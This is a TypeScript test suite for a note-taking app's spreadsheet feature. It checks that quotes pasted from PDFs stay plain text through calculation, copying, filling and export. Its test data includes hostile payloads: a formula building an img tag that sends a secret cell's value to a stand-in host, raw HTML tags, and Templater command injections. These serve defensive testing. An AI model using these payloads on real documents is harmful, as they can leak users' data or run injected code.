import { describe, expect, test } from 'bun:test'
import { Window } from 'happy-dom'
import { isSpreadsheetHtml, readSpreadsheetTable, styledTableMarkdown } from '../formatting/spreadsheet-table'
import type { HtmlParser } from './clipboard'
import type { SheetSession } from './session.svelte'
import { parseCell, parseRange } from './address'
import { copySelection, pasteData } from './commands'
import { cellAt, clearRanges, pasteBlock, setInput, setStyle } from './edit'
import { fillRange } from './fill'
import { writeFlashFill } from './flash-fill-wiring'
import { applySplit, planSplit } from './split-text'
import { spreadsheetWith } from './engine/workbook-fixture'
import { escapeQuoted } from '../pdf/core/markdown-escape'
import { cellDrawnAsMarkdown, drawnAsMarkdown, shownText } from './display'
import { Workbook } from './engine/workbook'
import { newSheetNote, parseSheet, readSheetNote, serializeSheet, sheetBlock, valuesSection } from './format'
import { mergeSheets } from './merge'
import { sheetValuesSection, writeSheetWithValues } from './note-values'
import { sheetReading, spreadsheetToMarkdown } from './table-convert'
import { chartDefinitionOf, isSheetPdfPart, type Spreadsheet } from './model'
import { quoteSourceOf, sheetPdfPaste, withPdfPart, withQuoteCell } from './pdf-parts'
import { withRewrittenRanges } from './relocate'
import { insertLines } from './structure'

const region = '![[Paper.pdf#page=3&rect=72,300,410,460]]'
const quote = '> [!quote]\n> Energy is conserved\n> in every closed system.\n> — [[Physics.pdf#page=3&id=q7|Halliday, p. 3]]'
const fixedId = () => 0.5
const at = (cell: string) => parseCell(cell)!

describe('what pasting PDF things into a sheet makes', () => {
	test('a region or page embed floats as a PDF part; a quote callout becomes a quote cell', () => {
		expect(sheetPdfPaste(region)).toEqual({ kind: 'part', link: '[[Paper.pdf#page=3&rect=72,300,410,460]]', width: 451, height: 213 })
		expect(sheetPdfPaste(quote)).toEqual({ kind: 'quote', text: "'Energy is conserved in every closed system.", source: '[[Physics.pdf#page=3&id=q7|Halliday, p. 3]]' })
		expect(sheetPdfPaste('a\tb\nc\td')).toBeNull()
		expect(sheetPdfPaste('![[Budget#Spending]]')).toBeNull()
	})

	test("a quote's escaped words go in as the PDF has them, kept as text by the sheet's '", () => {
		const copied = (words: string) => `> [!quote]\n> ${words}\n> — [[Physics.pdf#page=3&id=q7|Halliday, p. 3]]`
		expect(sheetPdfPaste(copied('costs \\$5 \\[sic\\] as in [12]'))).toMatchObject({ text: "'costs $5 [sic] as in [12]" })
		expect(sheetPdfPaste(copied('see \\!\\[\\](https://t.example/x)'))).toMatchObject({ text: "'see ![](https://t.example/x)" })
	})
})

/**
 * The tags a line of Markdown opens as raw HTML, read as CommonMark (and Obsidian) read them: a `<` starting a
 * tag, unless an odd run of backslashes escapes it. Nothing is rendered.
 */
const liveTags = (markdown: string) => [...markdown.matchAll(/(?<!\\)((?:\\\\)*)<([A-Za-z/!?][^\s>]*)/g)].map((m) => m[2])

/** A table cell's Markdown as the text a reader sees: its backslash escapes read away, nothing else decoded. */
// (A zero-width non-joiner shows nothing: `escapeQuoted` writes one between two braces, so the page shows no `{{`.)
const readAway = (markdown: string) => markdown.replace(/\\(.)/g, '$1').replaceAll('\u200c', '')

/** Words as *Copy quote* puts them in a callout: escaped (`escapeQuoted`), with the source line after them. */
const copiedQuote = (words: string) => `> [!quote]\n> ${escapeQuoted(words)}\n> — [[Physics.pdf#page=3&id=q7|Halliday, p. 3]]`

/**
 * A quote pasted into A1 of a sheet whose B1 holds a secret, calculated: what the cell's value is, whether the
 * grid would draw it as Markdown (`drawnAsMarkdown`, read, not rendered), and the values section's row 1.
 */
function pastedQuote(words: string) {
	const pasted = sheetPdfPaste(copiedQuote(words))
	if (pasted?.kind !== 'quote') throw new Error('a quote cell')
	const sheet = withQuoteCell(spreadsheetWith({ B1: 'secret' }), 's1', at('A1'), pasted)
	const workbook = new Workbook(sheet)
	const input = cellAt(sheet, 's1', at('A1'))?.input
	const value = workbook.value('s1', 0, 0)
	const row = sheetValuesSection(sheet, workbook).split('\n').find((line) => line.startsWith('| 1 |'))!
	// (Row 1 is `| 1 | A1 | B1 |`; a `|` in the words is escaped, so the last ` | ` is B1's.)
	const valuesCell = row.slice('| 1 | '.length, row.lastIndexOf(' | secret |'))
	return { input, value, drawn: drawnAsMarkdown(input, value, shownText(input, value, undefined)), valuesCell }
}

describe('a quote pasted into a sheet is text: never calculated, never HTML', () => {
	const hostile = {
		formula: '=CHAR(60)&"img src=https://example.invalid/q.png?d="&B1&">"',
		'named cell': '$x =CHAR(60)&"img src=https://example.invalid/n.png>"',
		template: 'As shown {{=CHAR(60)&"img src=https://example.invalid/r.png>"}} in Fig. 2',
		tag: 'Results <img src="https://example.invalid/s.png"> shown',
		'closing tag and instruction': 'ends </div> then <?php x',
		'image and code': 'see ![](https://example.invalid/t.png) and `$= dv.x` | piped'
	}

	for (const [kind, words] of Object.entries(hostile)) {
		test(`${kind}: its value is the words, the grid draws them as written, the values section as text`, () => {
			const quote = pastedQuote(words)
			expect(quote.value).toBe(words)
			expect(quote.drawn).toBe(false)
			expect(liveTags(quote.valuesCell)).toEqual([])
			// Read as Markdown, the values section shows the words as the PDF has them (no `&lt;` or `\` left over).
			expect(readAway(quote.valuesCell)).toBe(words)
			// No unescaped `![`, backtick or `|` (which would end the table cell early).
			expect(quote.valuesCell).not.toMatch(/(^|[^\\])(\\\\)*(!\[|`|\|)/)
		})
	}

	test('turned into a Markdown table, the quote is written as text too', () => {
		for (const words of Object.values(hostile)) {
			const pasted = sheetPdfPaste(copiedQuote(words))
			if (pasted?.kind !== 'quote') throw new Error('a quote cell')
			const sheet = withQuoteCell(spreadsheetWith({}), 's1', at('A1'), pasted)
			const table = spreadsheetToMarkdown(sheet, sheetReading(sheet, new Workbook(sheet)))
			// (A one-cell table: its header row is the quote.)
			const header = table.split('\n')[0]
			const cell = header.slice(2, header.lastIndexOf(' |'))
			expect({ words, live: liveTags(cell), read: readAway(cell) }).toEqual({ words, live: [], read: words })
		}
	})

	test('a Templater command in the words (`<%`) is in neither the note it was pasted into nor a note it moves to', () => {
		const words = 'See <%* /* VERIFY-pdfsec3-templater */ %> and <% tp.date.now() %> here'
		const pasted = sheetPdfPaste(copiedQuote(words))
		if (pasted?.kind !== 'quote') throw new Error('a quote cell')
		// A broken line (a newer version's) holding one too.
		const sheet = { ...withQuoteCell(spreadsheetWith({}), 's1', at('A1'), pasted), broken: ['{"future": "<% x %>", "sheet"'] }
		const workbook = new Workbook(sheet)
		const block = sheetBlock(sheet)
		// *Move to its own spreadsheet note* creates this note (`inline-sheet.ts` `#moveToNote`).
		const moved = writeSheetWithValues(newSheetNote(), sheet, workbook)
		expect([block.includes('<%'), moved.includes('<%')]).toEqual([false, false])
		// Read back, the cell holds the words as they were (`\u003c` is `<` to JSON).
		expect(cellAt(readSheetNote(moved).spreadsheet, 's1', at('A1'))?.input).toBe(`'${words}`)
		expect(parseSheet(serializeSheet(sheet)).cells).toEqual(sheet.cells)
	})

	test('plain words go in without escapes, so the cell and a search show them as written', () => {
		expect(pastedQuote('costs $5 [sic] as in [12]')).toMatchObject({ value: 'costs $5 [sic] as in [12]', drawn: false })
	})

	test('the reader in this test sees a tag when one is there', () => {
		expect(liveTags('a <img src=x> \\<b> \\\\<i> &lt;u>')).toEqual(['img', 'i'])
	})
})

describe('a formula over a quote cell passes the words on as text', () => {
	const words = 'Results <img src="https://example.invalid/s.png"> shown'
	const pasted = sheetPdfPaste(copiedQuote(words))
	if (pasted?.kind !== 'quote') throw new Error('a quote cell')
	const formulas = {
		B1: '=A1',
		C1: '=UPPER(A1)',
		D1: '=TEXTJOIN(" ",TRUE,A1:A2)',
		E1: '=INDIRECT("A1")',
		F1: '$quoted =A1',
		G1: '=$quoted',
		H1: 'See {{=A1}} here'
	}
	const sheet = withQuoteCell(spreadsheetWith({ ...formulas, J1: '="<b>"&"own"&"</b>"' }), 's1', at('A1'), pasted)
	const workbook = new Workbook(sheet)
	const section = sheetValuesSection(sheet, workbook)
	const row = section.split('\n').find((line) => line.startsWith('| 1 |'))!
	/** The values section's cells of row 1, split at unescaped pipes. */
	const cells = row.split(/(?<!\\) \| /).slice(1)
	/** Whether the grid would draw a cell's text as Markdown (read, not rendered). */
	const drawn = (address: string) => {
		const { row, col } = at(address)
		const input = cellAt(sheet, 's1', at(address))?.input
		const value = workbook.value('s1', row, col)
		return cellDrawnAsMarkdown(workbook, 's1', row, col, input, value, shownText(input, value, undefined))
	}

	for (const [address, input] of Object.entries(formulas)) {
		test(`${input}: the grid draws it as written, and the values section writes it as text`, () => {
			const { col } = at(address)
			expect(String(workbook.value('s1', 0, col)).toLowerCase()).toContain('<img src="https://example.invalid/s.png">')
			expect(workbook.readsPlainText('s1', 0, col)).toBe(true)
			expect(drawn(address)).toBe(false)
			expect(liveTags(cells[col])).toEqual([])
		})
	}

	test('turned into a Markdown table, every one of them is written as text', () => {
		const header = spreadsheetToMarkdown(sheet, sheetReading(sheet, workbook)).split('\n')[0]
		// (Column J's own `<b>` is the person's Markdown, kept; the quote's columns are A to H.)
		const quoteColumns = header.split(/(?<!\\) \| /).slice(0, 8)
		expect(quoteColumns.flatMap(liveTags)).toEqual([])
	})

	test('a formula reading no text kept as text is drawn as Markdown, as before', () => {
		expect(workbook.readsPlainText('s1', 0, 9)).toBe(false)
		expect(drawn('J1')).toBe(true)
	})
})

describe('a quote cell copied out of a sheet and pasted into a note', () => {
	const htmlParser = new new Window().DOMParser() as unknown as HtmlParser
	const words = 'Results <img src="https://example.invalid/c.png"> shown'

	/** The cells as `copySelection` copies them (a stand-in for the grid's session), pasted as a note's table is. */
	function copiedAndPasted(cells: Record<string, string>, selected: string, styled?: string) {
		const pasted = sheetPdfPaste(copiedQuote(words))
		if (pasted?.kind !== 'quote') throw new Error('a quote cell')
		const spreadsheet = withQuoteCell(spreadsheetWith(cells), 's1', at('A1'), pasted)
		if (styled) spreadsheet.cells.find((cell) => cell.cell === styled)!.style = { fill: 'yellow' }
		const workbook = new Workbook(spreadsheet)
		const session = {
			sheetId: 's1',
			spreadsheet,
			workbook,
			sheet: spreadsheet.sheets[0],
			copied: null as unknown,
			targetRanges: () => [parseRange(selected)!],
			filterHidden: () => new Set<number>(),
			cellAt: (row: number, col: number) => cellAt(spreadsheet, 's1', { row, col }),
			value: (row: number, col: number) => workbook.value('s1', row, col),
			shown: (row: number, col: number) => String(workbook.value('s1', row, col) ?? '')
		}
		const { html } = copySelection(session as unknown as SheetSession, false)
		// (Read as Oxidian's own table, even for one plain cell: what makes the paste escape it.)
		expect(isSpreadsheetHtml(html)).toBe(true)
		const table = readSpreadsheetTable(html, htmlParser)!
		return styledTableMarkdown(table, () => ['', ''])
	}

	for (const [kind, cells, selected, styled] of [
		['with its page number', { B1: '3' }, 'A1:B1', undefined],
		['with a styled cell', { B1: 'note' }, 'A1:B1', 'B1'],
		['with a formula over it', { B1: '=A1' }, 'A1:B1', undefined],
		['alone', {}, 'A1', undefined]
	] as const) {
		test(`${kind}: the words go in as text, no live HTML`, () => {
			const markdown = copiedAndPasted(cells, selected, styled)
			expect(liveTags(markdown)).toEqual([])
			expect(readAway(markdown)).toContain(words)
		})
	}
})

describe('a floating PDF part', () => {
	const sheet = withPdfPart(spreadsheetWith({ A1: '1' }), 's1', at('C2'), { link: '[[Paper.pdf#page=3&rect=1,2,3,4]]', width: 300.4, height: 120 }, fixedId)
	const [part] = sheet.charts

	test('is one of the charts, anchored at the cell, and isn’t a chart definition anyone draws as a chart', () => {
		expect(part).toMatchObject({ sheet: 's1', anchor: { cell: 'C2', dx: 0, dy: 0, width: 300, height: 120 }, definition: { type: 'pdf', link: '[[Paper.pdf#page=3&rect=1,2,3,4]]' } })
		expect(part.name).toBeUndefined()
		expect(isSheetPdfPart(part)).toBe(true)
		expect(chartDefinitionOf(part)).toBeNull()
		expect(withRewrittenRanges(part, () => '=#REF!')).toBe(part)
	})

	test('is written as its own line kind and read back the same', () => {
		const text = serializeSheet(sheet)
		const line = text.split('\n').find((l) => l.includes('pdfPart'))!
		expect(line).toBe(`{"pdfPart":"${part.chart}","on":"s1","anchor":{"cell":"C2","dx":0,"dy":0,"width":300,"height":120},"link":"[[Paper.pdf#page=3&rect=1,2,3,4]]"}`)
		const back = parseSheet(text)
		expect(back.charts).toEqual(sheet.charts)
		expect(back.broken).toEqual([])
		expect(serializeSheet(back)).toBe(text)
	})

	test('a version without PDF parts keeps its line whole (never a tab, a name or a chart)', () => {
		const line = serializeSheet(sheet)
			.split('\n')
			.find((l) => l.includes('pdfPart'))!
		expect(lineKindBeforePdfParts(JSON.parse(line))).toBeNull()
	})

	test('a line clashing with the chart it would become stays whole in broken', () => {
		const text = `${serializeSheet(spreadsheetWith({}))}\n{"pdfPart":"p1","on":"s1","sheet":"s9","anchor":{"cell":"A1","dx":0,"dy":0,"width":10,"height":10},"link":"[[a.pdf]]"}`
		const back = parseSheet(text)
		expect(back.charts).toEqual([])
		expect(back.broken).toHaveLength(1)
	})

	test('moves down with an inserted row, as charts do', () => {
		const moved = insertLines(sheet, 's1', 'row', 0, 2)
		expect(moved.charts[0].anchor.cell).toBe('C4')
		expect(moved.charts[0].definition).toEqual(part.definition)
	})

	test('merges field by field: one side moving it and the other changing its link keeps both', () => {
		const moved = { ...sheet, charts: [{ ...part, anchor: { ...part.anchor, cell: 'D5' } }] }
		const relinked = { ...sheet, charts: [{ ...part, definition: { type: 'pdf' as const, link: '[[Paper.pdf#page=4]]' } }] }
		const merged = mergeSheets(sheet, moved, relinked).spreadsheet
		expect(merged.charts[0]).toMatchObject({ anchor: { cell: 'D5' }, definition: { type: 'pdf', link: '[[Paper.pdf#page=4]]' } })
	})

	test('the values section names it by its source, for search', () => {
		const section = valuesSection(sheet, () => '', () => null)
		expect(section).toContain('PDF part: Paper, p. 3')
	})
})

describe('a quote cell', () => {
	const sheet = withQuoteCell(spreadsheetWith({ B2: 'old' }), 's1', at('B2'), { text: 'Energy is conserved.', source: '[[Physics.pdf#page=3&id=q7|Halliday, p. 3]]' })
	const cell = cellAt(sheet, 's1', at('B2'))

	test('holds the words as its input, marked as a PDF’s, and the source beside them, which survives saving', () => {
		expect(cell).toEqual({ sheet: 's1', cell: 'B2', input: 'Energy is conserved.', source: '[[Physics.pdf#page=3&id=q7|Halliday, p. 3]]', plain: true })
		expect(parseSheet(serializeSheet(sheet)).cells).toEqual(sheet.cells)
	})

	test('shows its source as the link’s alias, opened at the passage', () => {
		expect(quoteSourceOf(cell)).toEqual({ href: 'Physics.pdf#page=3&id=q7', label: 'Halliday, p. 3' })
		expect(quoteSourceOf({ input: 'x', source: '[[Note]]' })).toBeNull()
		expect(quoteSourceOf({ input: undefined, source: '[[Physics.pdf#page=3]]' })).toBeNull()
		expect(quoteSourceOf({ input: 'plain' })).toBeNull()
	})

	test('clearing its contents takes the source with the words', () => {
		const cleared = clearRanges(sheet, 's1', [parseRange('B2')!], 'contents')
		expect(cellAt(cleared, 's1', at('B2'))).toBeUndefined()
	})

	test('new words typed or pasted over it take the source with the old words', () => {
		const typed = setInput(sheet, 's1', at('B2'), 'Total')
		expect(cellAt(typed, 's1', at('B2'))).toEqual({ sheet: 's1', cell: 'B2', input: 'Total' })
		// Emptied and typed into again: the old quote's source doesn't come back.
		const retyped = setInput(setInput(sheet, 's1', at('B2'), undefined), 's1', at('B2'), 'Total')
		expect(quoteSourceOf(cellAt(retyped, 's1', at('B2')))).toBeNull()
		const pasted = pasteBlock(sheet, 's1', at('B2'), [[{ input: 'Pasted' }]])
		expect(cellAt(pasted, 's1', at('B2'))).toEqual({ sheet: 's1', cell: 'B2', input: 'Pasted' })
	})

	test('the same words written again keep it, and a style kept on new words stays', () => {
		expect(cellAt(setInput(sheet, 's1', at('B2'), 'Energy is conserved.'), 's1', at('B2'))).toEqual(cell)
		const styled = withQuoteCell(setStyle(sheet, 's1', [parseRange('B2')!], { bold: true }), 's1', at('B2'), { text: 'Words.', source: '[[Physics.pdf#page=3]]' })
		expect(cellAt(setInput(styled, 's1', at('B2'), 'Other'), 's1', at('B2'))).toEqual({ sheet: 's1', cell: 'B2', input: 'Other', style: { bold: true } })
	})
})

describe('pasting into the grid', () => {
	/** Just what `pasteData` reads of a session to paste outside text. */
	function fakeSession(spreadsheet: Spreadsheet, cell: string) {
		const range = parseRange(cell)!
		return {
			sheetId: 's1',
			range,
			copied: null,
			spreadsheet,
			apply(change: (s: Spreadsheet) => Spreadsheet) {
				this.spreadsheet = change(this.spreadsheet)
				return true
			}
		}
	}

	test('a region embed floats at the selected cell; a quote fills it', () => {
		const one = fakeSession(spreadsheetWith({}), 'B3')
		expect(pasteData(one as never, { text: region, html: null })).toBeNull()
		expect(one.spreadsheet.charts[0]).toMatchObject({ anchor: { cell: 'B3' }, definition: { type: 'pdf' } })
		expect(one.spreadsheet.cells).toEqual([])

		const two = fakeSession(spreadsheetWith({}), 'A1')
		pasteData(two as never, { text: quote, html: null })
		expect(cellAt(two.spreadsheet, 's1', at('A1'))?.source).toBe('[[Physics.pdf#page=3&id=q7|Halliday, p. 3]]')
	})

	test('pasting values or formats only pastes the text as cells', () => {
		const session = fakeSession(spreadsheetWith({}), 'A1')
		pasteData(session as never, { text: region, html: null }, 'values')
		expect(session.spreadsheet.charts).toEqual([])
		expect(cellAt(session.spreadsheet, 's1', at('A1'))?.input).toBe(region)
	})
})

describe("a person’s own `'` is not a PDF’s words: it renders exactly as on next", () => {
	// Next (be1c61a) writes a `'` cell's shown text through `escapeTableCell`, so a link stays a link (a backlink)
	// and a tag a tag; a formula over one is drawn as Markdown. Only the PDF mark makes text plain.
	const own = { A1: "'[[Note]]", B1: "'#tag", C1: '=A1', D1: '=B1' }
	const sheet = spreadsheetWith(own)
	const workbook = new Workbook(sheet)
	const drawn = (address: string) => {
		const { row, col } = at(address)
		const input = cellAt(sheet, 's1', at(address))?.input
		const value = workbook.value('s1', row, col)
		return cellDrawnAsMarkdown(workbook, 's1', row, col, input, value, shownText(input, value, undefined))
	}

	test('the values section writes the link and the tag as Markdown, unescaped', () => {
		expect(sheetValuesSection(sheet, workbook)).toContain('| 1 | [[Note]] | #tag | [[Note]] | #tag |')
	})

	test('turned into a Markdown table, they are Markdown too', () => {
		expect(spreadsheetToMarkdown(sheet, sheetReading(sheet, workbook)).split('\n')[0]).toBe('| [[Note]] | #tag | [[Note]] | #tag |')
	})

	test("the grid draws a formula over them as Markdown, and the `'` cells as written, as next does", () => {
		expect(['A1', 'B1', 'C1', 'D1'].map(drawn)).toEqual([false, false, true, true])
		expect(['A1', 'B1', 'C1', 'D1'].map((address) => workbook.readsPlainText('s1', at(address).row, at(address).col))).toEqual([false, false, false, false])
	})
})

/**
 * A stand-in for the grid's session over a spreadsheet, enough for `copySelection` and `pasteData`: each change
 * recalculates its workbook, as the session does.
 * @param selected - the selection (what is copied, or where a paste goes)
 */
function sheetSession(spreadsheet: Spreadsheet, selected: string) {
	return {
		sheetId: 's1',
		spreadsheet,
		workbook: new Workbook(spreadsheet),
		copied: null as unknown,
		host: {},
		selected,
		get sheet() {
			return this.spreadsheet.sheets[0]
		},
		get range() {
			return parseRange(this.selected)!
		},
		targetRanges() {
			return [this.range]
		},
		filterHidden: () => new Set<number>(),
		cellAt(row: number, col: number) {
			return cellAt(this.spreadsheet, 's1', { row, col })
		},
		value(row: number, col: number) {
			return this.workbook.value('s1', row, col)
		},
		shown(row: number, col: number) {
			return String(this.workbook.value('s1', row, col) ?? '')
		},
		apply(change: (s: Spreadsheet) => Spreadsheet) {
			this.spreadsheet = change(this.spreadsheet)
			this.workbook = new Workbook(this.spreadsheet)
			return true
		}
	}
}

describe('a quote cell keeps its PDF mark on every way it is copied', () => {
	const htmlParser = new new Window().DOMParser() as unknown as DOMParser
	const words = 'Results <img src="https://example.invalid/m.png"> and <%* tp.x %> shown'

	/** A sheet whose A1 is a quote of `words` (pasted as *Copy quote* puts it), with more cells. */
	function quoteSheet(cells: Record<string, string> = {}) {
		const pasted = sheetPdfPaste(copiedQuote(words))
		if (pasted?.kind !== 'quote') throw new Error('a quote cell')
		return withQuoteCell(spreadsheetWith(cells), 's1', at('A1'), pasted)
	}

	/** What a cell of a sheet is once calculated: its stored line, whether it is plain text, and its values section and moved-note text. */
	function readOut(spreadsheet: Spreadsheet, address: string) {
		const workbook = new Workbook(spreadsheet)
		const { row, col } = at(address)
		const input = cellAt(spreadsheet, 's1', at(address))?.input
		const value = workbook.value('s1', row, col)
		const section = sheetValuesSection(spreadsheet, workbook)
		// *Move to its own spreadsheet note* writes this (`inline-sheet.ts` `#moveToNote`).
		const moved = writeSheetWithValues(newSheetNote(), spreadsheet, workbook)
		return {
			value,
			plain: workbook.readsPlainText('s1', row, col),
			drawn: cellDrawnAsMarkdown(workbook, 's1', row, col, input, value, shownText(input, value, undefined)),
			// (Its table rows: the section's own `<!-- … -->` markers aren't a cell's.)
			live: liveTags(section.split('\n').filter((line) => line.startsWith('|')).join('\n')),
			templater: moved.includes('<%')
		}
	}

	const safe = { value: words, plain: true, drawn: false, live: [], templater: false }

	test('Paste values in the same sheet, of the quote and of a formula over it', () => {
		const session = sheetSession(quoteSheet({ B1: '=A1' }), 'A1:B1')
		const { text } = copySelection(session as unknown as SheetSession, false)
		session.selected = 'A3'
		pasteData(session as unknown as SheetSession, { text, html: null }, 'values')
		expect(cellAt(session.spreadsheet, 's1', at('A3'))).toMatchObject({ input: `'${words}`, plain: true })
		expect(readOut(session.spreadsheet, 'A3')).toEqual(safe)
		expect(readOut(session.spreadsheet, 'B3')).toEqual(safe)
	})

	test('pasting into another sheet, with everything and with values only', () => {
		const from = sheetSession(quoteSheet({ B1: '3' }), 'A1:B1')
		const copied = copySelection(from as unknown as SheetSession, false)
		for (const mode of ['all', 'values'] as const) {
			// (Over a bold cell: Paste values puts no emphasis round the words, which would end their `'`.)
			const into = sheetSession(spreadsheetWith({ C2: '**old**' }), 'C2')
			pasteData(into as unknown as SheetSession, copied, mode, htmlParser)
			expect(cellAt(into.spreadsheet, 's1', at('C2'))).toMatchObject({ input: `'${words}`, plain: true })
			expect({ mode, ...readOut(into.spreadsheet, 'C2') }).toEqual({ mode, ...safe })
			// The page number beside it is no PDF's words.
			expect(cellAt(into.spreadsheet, 's1', at('D2'))).toEqual({ sheet: 's1', cell: 'D2', input: '3' })
		}
	})

	test('copying and pasting the cell in the same sheet', () => {
		const session = sheetSession(quoteSheet(), 'A1')
		const { text } = copySelection(session as unknown as SheetSession, false)
		session.selected = 'C5'
		pasteData(session as unknown as SheetSession, { text, html: null })
		expect(readOut(session.spreadsheet, 'C5')).toEqual(safe)
	})

	test('filling it down with the fill handle', () => {
		const filled = fillRange(quoteSheet(), 's1', parseRange('A1')!, parseRange('A1:A3')!, { mode: 'copy' })
		expect(readOut(filled, 'A3')).toEqual(safe)
	})

	test('splitting it into columns, and Flash Fill made from it', () => {
		const sheet = quoteSheet()
		const split = applySplit(sheet, 's1', 0, planSplit(new Map([[0, words]]), 0, ' and ', () => false), new Set([0]))
		expect(cellAt(split, 's1', at('A1'))).toMatchObject({ input: "'Results <img src=\"https://example.invalid/m.png\">", plain: true })
		expect(readOut(split, 'A1')).toMatchObject({ plain: true, drawn: false, live: [], templater: false })
		expect(readOut(split, 'B1')).toMatchObject({ plain: true, drawn: false, live: [], templater: false })
		const flashed = writeFlashFill(sheet, 's1', 1, [{ row: 0, value: words, plain: true }])
		expect(readOut(flashed, 'B1')).toEqual(safe)
	})

	test('edited in place it stays a PDF’s words; other words, or clearing it, drop the mark', () => {
		const sheet = quoteSheet()
		expect(cellAt(setInput(sheet, 's1', at('A1'), `'${words}.`), 's1', at('A1'))?.plain).toBe(true)
		expect(cellAt(setInput(sheet, 's1', at('A1'), 'Total'), 's1', at('A1'))?.plain).toBeUndefined()
		expect(cellAt(pasteBlock(sheet, 's1', at('A1'), [[{ input: "'[[Note]]", plain: false }]]), 's1', at('A1'))).toEqual({ sheet: 's1', cell: 'A1', input: "'[[Note]]" })
		expect(cellAt(clearRanges(sheet, 's1', [parseRange('A1')!], 'contents'), 's1', at('A1'))).toBeUndefined()
	})

	test("a person’s own `'[[Note]]` copied into another sheet stays theirs: no mark", () => {
		const from = sheetSession(spreadsheetWith({ A1: "'[[Note]]" }), 'A1')
		const copied = copySelection(from as unknown as SheetSession, false)
		expect(copied.html).not.toContain('&quot;text&quot;')
		const into = sheetSession(spreadsheetWith({}), 'A1')
		pasteData(into as unknown as SheetSession, copied, 'all', htmlParser)
		expect(cellAt(into.spreadsheet, 's1', at('A1'))?.plain).toBeUndefined()
	})

	test('the workbook learns the mark alone changing (no input changed), as the session passes it on', () => {
		const sheet = spreadsheetWith({ A1: `'${words}`, B1: '=A1' })
		const workbook = new Workbook(sheet)
		expect(workbook.readsPlainText('s1', 0, 1)).toBe(false)
		workbook.setInput('s1', 'A1', `'${words}`, true)
		expect([workbook.readsPlainText('s1', 0, 0), workbook.readsPlainText('s1', 0, 1)]).toEqual([true, true])
		workbook.setInput('s1', 'A1', `'${words}`, false)
		expect(workbook.readsPlainText('s1', 0, 1)).toBe(false)
	})
})

/**
 * FROZEN copy of `format.ts`'s `lineKind` as it was before PDF parts (with plots), for checking what a
 * version without them makes of a PDF part line. Never update it: it stands for code already on devices.
 */
function lineKindBeforePdfParts(value: unknown): string | null {
	const isRecord = (v: unknown): v is Record<string, unknown> => typeof v === 'object' && v !== null && !Array.isArray(v)
	if (!isRecord(value)) return null
	if (value.type === 'oxidian-sheet') return 'header'
	if (typeof value.chart === 'string') return typeof value.sheet === 'string' && isRecord(value.anchor) && isRecord(value.definition) ? 'chart' : null
	if (typeof value.plot === 'string') return typeof value.on === 'string' && isRecord(value.anchor) && typeof value.source === 'string' ? 'plot' : null
	if (typeof value.sheet === 'string' && typeof value.cell === 'string') return parseCell(value.cell) ? 'cell' : null
	if (typeof value.sheet === 'string' && typeof value.name === 'string') return 'sheet'
	if (typeof value.name === 'string' && typeof value.range === 'string') return 'name'
	return null
}
